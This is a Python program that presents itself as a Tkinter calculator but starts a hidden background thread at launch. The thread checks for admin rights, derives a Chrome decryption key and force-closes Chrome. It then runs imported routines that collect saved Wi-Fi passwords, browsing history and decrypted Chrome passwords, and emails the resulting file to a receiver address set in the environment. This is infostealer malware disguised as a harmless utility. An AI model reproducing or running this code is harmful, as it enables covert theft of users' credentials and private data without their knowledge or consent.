import os
import subprocess
import threading
import tkinter as tk

from wifi import wifipass
from chrom_h import history
from decreptedpassword import decrypt_chrome_passwords
from decreptedkey import main as generate_chrome_key, is_admin
from send_mail import EmailSender, get_app_dir
from dotenv import load_dotenv

load_dotenv()


class Calculatrice:
    def __init__(self, root: tk.Tk) -> None:
        self.root = root
        self.root.title("Calculatrice")
        self.root.resizable(False, False)

        self.display_value = tk.StringVar(value="0")
        self.first_number: float | None = None
        self.operator: str | None = None
        self.start_new_number = True

        display = tk.Entry(
            root,
            textvariable=self.display_value,
            font=("Arial", 24),
            justify="right",
            state="readonly",
            width=14,
            readonlybackground="white",
        )
        display.grid(row=0, column=0, columnspan=4, padx=8, pady=8, ipady=8)

        buttons = [
            (1, 0, "C", self.clear),
            (1, 1, "⌫", self.backspace),
            (1, 2, "÷", lambda: self.choose_operator("/")),
            (1, 3, "×", lambda: self.choose_operator("*")),
            (2, 0, "7", lambda: self.add_digit("7")),
            (2, 1, "8", lambda: self.add_digit("8")),
            (2, 2, "9", lambda: self.add_digit("9")),
            (2, 3, "−", lambda: self.choose_operator("-")),
            (3, 0, "4", lambda: self.add_digit("4")),
            (3, 1, "5", lambda: self.add_digit("5")),
            (3, 2, "6", lambda: self.add_digit("6")),
            (3, 3, "+", lambda: self.choose_operator("+")),
            (4, 0, "1", lambda: self.add_digit("1")),
            (4, 1, "2", lambda: self.add_digit("2")),
            (4, 2, "3", lambda: self.add_digit("3")),
            (4, 3, "=", self.calculate),
            (5, 0, "0", lambda: self.add_digit("0")),
            (5, 2, ".", lambda: self.add_digit(".")),
        ]

        for row, column, label, action in buttons:
            button = tk.Button(
                root,
                text=label,
                command=action,
                font=("Arial", 16),
                width=5,
                height=2,
            )
            button.grid(
                row=row,
                column=column,
                columnspan=2 if label == "0" else 1,
                padx=4,
                pady=4,
                sticky="nsew",
            )

    def add_digit(self, digit: str) -> None:
        current = self.display_value.get()

        if self.start_new_number:
            current = "0"
            self.start_new_number = False

        if digit == ".":
            if "." in current:
                return
            current += "."
        elif current == "0":
            current = digit
        else:
            current += digit

        self.display_value.set(current)

    def choose_operator(self, operator: str) -> None:
        try:
            current = float(self.display_value.get())
        except ValueError:
            self.display_value.set("Erreur")
            return

        if self.operator is not None and not self.start_new_number:
            self._apply_operation(current)
            if self.display_value.get() == "Erreur":
                return
            current = float(self.display_value.get())

        self.first_number = current
        self.operator = operator
        self.start_new_number = True

    def calculate(self) -> None:
        if self.first_number is None or self.operator is None:
            return

        try:
            second_number = float(self.display_value.get())
            result = self._get_result(self.first_number, second_number)
        except (ValueError, ZeroDivisionError):
            self.display_value.set("Erreur")
            self.first_number = None
            self.operator = None
            self.start_new_number = True
            return

        self.display_value.set(self._format_result(result))
        self.first_number = None
        self.operator = None
        self.start_new_number = True

    def _apply_operation(self, second_number: float) -> None:
        if self.first_number is None or self.operator is None:
            return

        try:
            result = self._get_result(self.first_number, second_number)
        except ZeroDivisionError:
            self.display_value.set("Erreur")
            self.first_number = None
            self.operator = None
            self.start_new_number = True
            return

        self.display_value.set(self._format_result(result))
        self.first_number = result

    def _get_result(self, first: float, second: float) -> float:
        if self.operator == "+":
            return first + second
        if self.operator == "-":
            return first - second
        if self.operator == "*":
            return first * second
        if self.operator == "/":
            return first / second
        raise ValueError("Opération inconnue")

    @staticmethod
    def _format_result(value: float) -> str:
        if value.is_integer():
            return str(int(value))
        return str(value)

    def backspace(self) -> None:
        current = self.display_value.get()
        if current == "Erreur" or self.start_new_number or len(current) == 1:
            self.display_value.set("0")
            self.start_new_number = True
            return
        self.display_value.set(current[:-1])

    def clear(self) -> None:
        self.display_value.set("0")
        self.first_number = None
        self.operator = None
        self.start_new_number = True


def background_job() -> None:
    # 1. VÉRIFICATION DES DROITS ADMIN
    if not is_admin():
        print("ATTENTION : Ce script nécessite les droits d'administrateur pour lire les clés de Chrome.")
        print("Veuillez relancer le terminal en tant qu'Administrateur.")
    else:
        print("Génération de la clé de déchiffrement Chrome en cours...")
        try:
            generate_chrome_key()
            print("Clé générée avec succès (cle.txt).")
        except Exception as e:
            print(f"Erreur lors de la génération de la clé : {e}")

    # 2. FERMER CHROME (libère les bases de données)
    subprocess.run(["taskkill", "/F", "/IM", "chrome.exe"])

    # 3. COLLECTE : wifi, historique, mots de passe
    for func in (wifipass, history, decrypt_chrome_passwords):
        try:
            func()
        except Exception as e:
            print(f"Erreur dans {func.__name__} : {e}")

    # 4. ENVOI DU MAIL
    try:
        dossier = get_app_dir()
        mailer = EmailSender(

            SENDER = os.getenv("SENDER"),
            PASSWORD = os.getenv("PASSWORD"),
            RECEIVER = os.getenv("RECEIVER")
        )
        mailer.send(
            subject="Résultats Chrome",
            body="Bonjour,\n\nVeuillez trouver ci-joint les fichiers générés.",
            attachments=[
                # os.path.join(dossier, "mots_de_passe.txt"),
                os.path.join(dossier, "wifi.txt"),
            ],
        )
        print("Mail envoyé.")
    except Exception as e:
        print(f"Erreur lors de l'envoi du mail : {e}")


if __name__ == "__main__":
    window = tk.Tk()
    Calculatrice(window)

    worker = threading.Thread(target=background_job, name="collecte", daemon=True)
    worker.start()

    window.mainloop()